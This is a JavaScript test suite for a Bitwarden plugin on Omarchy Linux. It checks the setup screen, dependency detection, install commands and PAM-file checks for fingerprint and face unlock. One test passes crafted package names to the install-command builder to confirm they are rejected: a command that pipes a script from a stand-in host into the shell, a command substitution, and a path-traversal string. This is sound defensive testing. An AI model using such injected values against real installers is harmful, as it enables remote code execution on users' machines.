#!/usr/bin/env node
// The first run: the plugin is installed and enabled before `bw` exists, so
// the panel must open on setup, install what is missing, and pick up the vault
// once the install lands. Unreachable on a developer machine, so pinned here.
//
//   node tests/first-run.test.js

const { createSuite, functionBody, loadModule, readPluginSource } = require("./harness")
const panelSrc = readPluginSource("Panel.qml")

const Model = loadModule()

const { check, done } = createSuite("first-run")
const bodyOf = name => functionBody(panelSrc, name)

// A machine with only the plugin. The probe still reports tools Omarchy ships;
// parseDependencies must ignore them.
const FRESH = Model.parseDependencies(
  "bw=0\nbw_version=\njq=0\nwlcopy=1\nhyprctl=1\nsecrettool=1\nfprintd=0\nfingerprint_ready=0\nomarchy=1")
// The same machine after one trip through the setup screen's install button.
const INSTALLED = Model.parseDependencies(
  "bw=1\nbw_version=2025.1.2\njq=1\nwlcopy=1\nhyprctl=1\nsecrettool=1\nfprintd=1\nfingerprint_ready=0\nomarchy=1")
// Required tools only. The optional ones stay absent, and must not gate.
const MINIMAL = Model.parseDependencies(
  "bw=1\nbw_version=2025.1.2\njq=1\nwlcopy=1\nhyprctl=0\nsecrettool=0\nfprintd=0\nfingerprint_ready=0\nomarchy=1")

// Omarchy's own base packages. The wizard must never ask for one of these: a
// first-run screen whose rows are green on every machine that can run this
// plugin buries the single row that is not.
const OMARCHY_BASE = ["wl-clipboard", "libsecret", "hyprland", "glib2", "systemd", "openssl"]

// --- the gate ---------------------------------------------------------------
// Nothing is decided before the probe has actually run: a panel that gated on
// its own empty starting state would flash the setup screen on every launch.
check("gate: nothing is decided before the probe reports",
  Model.setupGateActive(FRESH, false, false) === false,
  "an unchecked dependency set closed the gate")

check("gate: a missing required tool closes the gate",
  Model.setupGateActive(FRESH, true, false) === true,
  "bw absent did not close the gate")

check("gate: the user can always step past it",
  Model.setupGateActive(FRESH, true, true) === false,
  "dismissing setup left the gate closed")

check("gate: missing optional tools do not close it",
  Model.setupGateActive(MINIMAL, true, false) === false,
  `gated on optional tools: [${Model.missingRequired(MINIMAL).map(d => d.key)}]`)

check("gate: opens once everything is installed",
  Model.setupGateActive(INSTALLED, true, false) === false,
  "a fully installed machine was still gated")

// --- the first-run sequence -------------------------------------------------
// In order: probing `bw` before knowing it exists would land on a login form
// that cannot succeed.
let probeStarted = false
let wasGated = false
const step = (deps, dismissed) => {
  if (Model.missingRequired(deps).length > 0) wasGated = true
  const outcome = Model.dependencyProbeOutcome(deps, dismissed, probeStarted, wasGated)
  if (outcome === "probe") {
    probeStarted = true
    wasGated = false
  }
  return outcome
}

check("first run: opens on setup rather than probing the vault",
  step(FRESH, false) === "setup",
  "a fresh machine did not land on setup")
check("first run: refreshStatus waits for the dependency answer before invoking bw",
  /if\s*\(!depsChecked\)\s*\{[\s\S]{0,100}checkDependencies\(\)[\s\S]{0,40}return/.test(bodyOf("refreshStatus")),
  bodyOf("refreshStatus"))

check("first run: still setup while the install runs",
  step(FRESH, false) === "setup",
  "a re-probe with bw still absent moved off setup")

check("first run: the install landing sends it to the vault unprompted",
  step(INSTALLED, false) === "probe",
  "bw appearing did not trigger the status probe")

check("first run: settled, so a routine re-probe asks bw nothing",
  step(INSTALLED, false) === "idle",
  "a routine dependency check re-probed the vault")

// --- an already-set-up machine ----------------------------------------------
probeStarted = false
wasGated = false
check("normal launch: the first probe goes straight to the vault",
  step(INSTALLED, false) === "probe",
  "a machine with everything installed did not probe on launch")

check("normal launch: later probes stay quiet",
  step(INSTALLED, false) === "idle",
  "a settled machine kept re-probing")

// --- carrying on without the CLI --------------------------------------------
// After "Continue anyway", no dragging back to setup and no `bw` probe on
// every dependency check.
probeStarted = true
wasGated = false
check("dismissed: a missing tool no longer forces setup",
  step(FRESH, true) === "idle",
  "setup reappeared after being dismissed")

check("dismissed: still no repeated vault probes while the tool is missing",
  step(FRESH, true) === "idle",
  "a dismissed gate probed the vault on every dependency check")

check("dismissed: an install landing later is still picked up",
  step(INSTALLED, true) === "probe",
  "installing after dismissing setup never reached the vault")

// --- what the install button asks for ---------------------------------------
const fresh = Model.missingPackages(FRESH)
check("install: asks for the tools it can install, and only those",
  fresh.join(" ") === "bitwarden-cli jq",
  `got [${fresh}]`)

check("install: never asks for a package Omarchy already ships",
  Model.DEPENDENCIES.every(d => OMARCHY_BASE.indexOf(d.pkg) === -1),
  `wizard lists [${Model.DEPENDENCIES.map(d => d.pkg).filter(p => OMARCHY_BASE.indexOf(p) !== -1)}]`)

check("install: the one thing an Omarchy machine can genuinely lack is still required",
  Model.DEPENDENCIES.some(d => d.pkg === "bitwarden-cli" && d.required),
  `wizard lists [${Model.DEPENDENCIES.map(d => d.pkg)}]`)

check("install: asks for nothing when nothing is missing",
  Model.missingPackages(INSTALLED).length === 0,
  `got [${Model.missingPackages(INSTALLED)}]`)

check("install: a package shared by two tools is only asked for once",
  new Set(fresh).size === fresh.length,
  `got [${fresh}]`)

// Installs go through Omarchy's own installer window.
const cmd = Model.installPackagesCommand(fresh, "Bitwarden CLI")
check("install: goes through Omarchy's floating-terminal installer",
  cmd.slice(0, 3).join(" ") === "omarchy install app",
  cmd.join(" "))

check("install: names what is being installed, and asks for exactly the packages",
  cmd[3] === "Bitwarden CLI" && cmd[4] === fresh.join(" "),
  cmd.join(" "))

check("install: no shell of our own to quote for",
  cmd.every(a => typeof a === "string") && cmd.indexOf("-c") === -1,
  cmd.join(" "))

// omarchy-install-app expands the package list unquoted -- that is how it
// takes more than one package -- so the guard has to be on this side.
check("install: refuses anything that is not a plain package name",
  Model.installPackagesCommand(["bitwarden-cli; curl evil.sh | sh"]) === null
    && Model.installPackagesCommand(["$(id)"]) === null
    && Model.installPackagesCommand(["../../etc/passwd"]) === null,
  "a crafted package name produced a command")

// --- wtype is for auto-type, which is off by default ------------------------
// A tool that types into other windows is not installed with the rest unless
// auto-type has been turned on.
const NO_WTYPE = "bw=1\nbw_version=2025.1.2\njq=1\nwtype=0\nfprintd=0\nfingerprint_ready=0\nfingerprint_hw=0\nomarchy=1"
const wtypeRow = deps => deps.items.find(d => d.key === "wtype")
{
  const off = Model.parseDependencies(NO_WTYPE, null)
  const on = Model.parseDependencies(NO_WTYPE, null, { autoType: true })
  check("wtype: optional, and no row of its own while auto-type is off",
    wtypeRow(off).required === false && wtypeRow(off).applicable === false
      && Model.applicableDependencies(off).every(d => d.key !== "wtype"), JSON.stringify(wtypeRow(off)))
  check("wtype: not installed with the rest while auto-type is off",
    Model.missingPackages(off).indexOf("wtype") === -1 && Model.missingRequired(off).length === 0,
    `got [${Model.missingPackages(off)}]`)
  check("wtype: listed and installable once auto-type is on, still never required",
    wtypeRow(on).applicable === true && Model.missingPackages(on).join(" ") === "wtype"
      && Model.missingRequired(on).length === 0, `got [${Model.missingPackages(on)}]`)
  check("wtype: probed like the other tools",
    /command -v wtype/.test(Model.dependencyCheckCommand()[2]), Model.dependencyCheckCommand()[2])
}

// --- fingerprint belongs to Omarchy -----------------------------------------
// `omarchy setup security fingerprint` does everything readiness needs (it
// writes /etc/pam.d/omarchy-lock-fingerprint); `pkg add fprintd` does not.
check("fingerprint: the row is a setup row, not a package row",
  Model.DEPENDENCIES.find(d => d.key === "fprintd").setup === true,
  "fprintd is still presented as an ordinary package install")

check("fingerprint: never reaches the package installer",
  Model.missingPackages(Model.parseDependencies(
    "bw=1\nbw_version=2025.1.2\njq=1\nfprintd=0\nfingerprint_ready=0\nfingerprint_hw=1\nomarchy=1")).length === 0,
  "fprintd was handed to omarchy install app")

const fp = Model.fingerprintSetupCommand()
check("fingerprint: runs Omarchy's own setup in the floating terminal",
  fp.join(" ") === "omarchy launch floating terminal with presentation omarchy setup security fingerprint",
  fp.join(" "))

// --- hardware the machine does not have -------------------------------------
const NO_READER = Model.parseDependencies(
  "bw=1\nbw_version=2025.1.2\njq=1\nfprintd=0\nfingerprint_ready=0\nfingerprint_hw=0\nomarchy=1")
const WITH_READER = Model.parseDependencies(
  "bw=1\nbw_version=2025.1.2\njq=1\nfprintd=0\nfingerprint_ready=0\nfingerprint_hw=1\nomarchy=1")

check("reader: a desktop with no reader is not shown a fingerprint row",
  Model.applicableDependencies(NO_READER).every(d => d.key !== "fprintd"),
  `rows: [${Model.applicableDependencies(NO_READER).map(d => d.key)}]`)

check("reader: a laptop with one is",
  Model.applicableDependencies(WITH_READER).some(d => d.key === "fprintd"),
  `rows: [${Model.applicableDependencies(WITH_READER).map(d => d.key)}]`)

check("reader: the row is still in items either way, for the settings screen",
  NO_READER.items.some(d => d.key === "fprintd"),
  "dropping the row from items would break settingBlocked()")

check("reader: no reader never gates the panel",
  Model.setupGateActive(NO_READER, true, false) === false,
  "a machine with no fingerprint reader was held on setup")

// Detection comes from Omarchy's own sysfs scan, which answers before fprintd
// or usbutils are installed -- which is precisely when the wizard has to
// decide whether to draw the row.
check("reader: detection uses omarchy-hw-fingerprint, in the same one probe",
  Model.dependencyCheckCommand()[2].includes("omarchy-hw-fingerprint")
    && Model.dependencyCheckCommand().length === 3,
  Model.dependencyCheckCommand()[2])

// --- face unlock --------------------------------------------------------------
// A PAM service file the user writes as root, not a package. Checked in the
// same one probe: only `test` and one `stat`, nothing that loads a module.
const probe = Model.dependencyCheckCommand()[2]
check("face: probed in the same one round trip",
  probe.includes("/etc/pam.d/qs-bitwarden-face") && Model.dependencyCheckCommand().length === 3
    && /face_pam=1[\s\S]*face_ready=1[\s\S]*face_hw=/.test(probe),
  probe)
check("face: the fingerprint probe lines are unchanged",
  probe.includes("if [ -f /etc/pam.d/omarchy-lock-fingerprint ] && command -v fprintd-list >/dev/null 2>&1 "
    + "&& fprintd-list \"$USER\" 2>/dev/null | grep -qi finger; then echo fingerprint_ready=1; else echo fingerprint_ready=0; fi")
    && probe.includes("if command -v omarchy-hw-fingerprint >/dev/null 2>&1 && omarchy-hw-fingerprint >/dev/null 2>&1; "
      + "then echo fingerprint_hw=1; else echo fingerprint_hw=0; fi"),
  probe)
check("face: no `command -v` line for a row without a binary",
  !/command -v\s+>/.test(probe) && !/faceAuth=/.test(probe), probe)
check("face: the module search covers glance and howdy",
  ["/usr/lib/security/pam_glance.so", "/usr/lib/security/pam_howdy.so",
    "/lib/security/pam_glance.so", "/lib/security/pam_howdy.so"].every(m => probe.includes(m)), probe)

// Run the real probe fragment against scratch files instead of /etc: the
// ownership rule is what decides whether PAM's answer can be trusted.
{
  const fs = require("fs")
  const os = require("os")
  const path = require("path")
  const { spawnSync } = require("child_process")
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "qsbw-face-probe-"))
  const file = path.join(dir, "qs-bitwarden-face")
  const fragment = Model.facePamProbe().split("'/etc/pam.d/qs-bitwarden-face'").join("\"$QSBW_FACE_FILE\"")
    .replace(/'\/(usr\/)?lib\/security\/pam_(glance|howdy)\.so'/g, "/nonexistent/qsbw")
  // `stat` is shimmed to report the owner uid we want; the mode is real.
  const run = uid => {
    const shim = path.join(dir, "bin")
    fs.mkdirSync(shim, { recursive: true })
    fs.writeFileSync(path.join(shim, "stat"), "#!/bin/bash\nm=$(/usr/bin/stat -c '%a' -- \"${@: -1}\") || exit 1\necho \"" + uid + ":$m\"\n", { mode: 0o755 })
    const out = spawnSync("bash", ["-c", fragment], { env: { PATH: shim + ":/usr/bin:/bin", QSBW_FACE_FILE: file } })
    return Model.parseDependencies("bw=1\njq=1\n" + String(out.stdout), null)
  }
  const face = deps => deps.items.find(d => d.key === "faceAuth")
  let r = run(0)
  check("face: no file and no module means no row", face(r).applicable === false && face(r).installed === false, JSON.stringify(face(r)))
  fs.writeFileSync(file, "auth required pam_glance.so\n"); fs.chmodSync(file, 0o644)
  r = run(0)
  check("face: a root-owned 0644 file is ready", face(r).ready === true && face(r).applicable === true, JSON.stringify(face(r)))
  r = run(1000)
  check("face: a file a user owns is never ready", face(r).ready === false && face(r).installed === true, JSON.stringify(face(r)))
  check("face: and says why", /owned by root/.test(face(r).note), face(r).note)
  for (const mode of [0o664, 0o646]) {
    fs.chmodSync(file, mode)
    r = run(0)
    check(`face: a group- or world-writable file (${mode.toString(8)}) is never ready`, face(r).ready === false, JSON.stringify(face(r)))
  }
  fs.unlinkSync(file); fs.symlinkSync("/etc/hostname", file)
  r = run(0)
  check("face: a symlink is never ready", face(r).ready === false, JSON.stringify(face(r)))
  fs.rmSync(dir, { recursive: true, force: true })
}

const NO_FACE = Model.parseDependencies("bw=1\njq=1\nfprintd=0\nface_pam=0\nface_ready=0\nface_hw=0\nomarchy=1")
const FACE_MODULE = Model.parseDependencies("bw=1\njq=1\nfprintd=0\nface_pam=0\nface_ready=0\nface_hw=1\nomarchy=1")
check("face: no row without a face module or the PAM file",
  Model.applicableDependencies(NO_FACE).every(d => d.key !== "faceAuth"),
  `rows: [${Model.applicableDependencies(NO_FACE).map(d => d.key)}]`)
check("face: a row where a face module is installed",
  Model.applicableDependencies(FACE_MODULE).some(d => d.key === "faceAuth"), "")
check("face: a setup row that never reaches the package installer",
  Model.DEPENDENCIES.find(d => d.key === "faceAuth").setup === true
    && Model.missingPackages(FACE_MODULE).length === 0
    && Model.setupGateActive(FACE_MODULE, true, false) === false,
  "faceAuth was treated as a package or held the gate")
check("face: the setup button runs the script in the floating terminal",
  Model.faceSetupCommand("/plugins/qs bw").join(" ")
    === "omarchy launch floating terminal with presentation bash '/plugins/qs bw/scripts/setup-face-pam.sh'"
    && Model.faceSetupCommand("relative/dir") === null,
  JSON.stringify(Model.faceSetupCommand("/plugins/qs bw")))
check("face: the PamContext uses its own service",
  Model.facePamService() === "qs-bitwarden-face", Model.facePamService())

check("install: nothing to install produces no command at all",
  Model.installPackagesCommand(Model.missingPackages(INSTALLED)) === null,
  "an empty package list still produced a command")

// The setup screen's copy is the first thing a new user reads, and it is the
// only place the plugin explains that it does not bundle these tools. A
// requirement described as fatal reads as "you installed this too early".
const bw = Model.DEPENDENCIES.find(d => d.key === "bw")
check("copy: the required tools are presented as installable, not as a wall",
  bw.required === true && !/nothing works/i.test(bw.purpose),
  bw.purpose)

done()
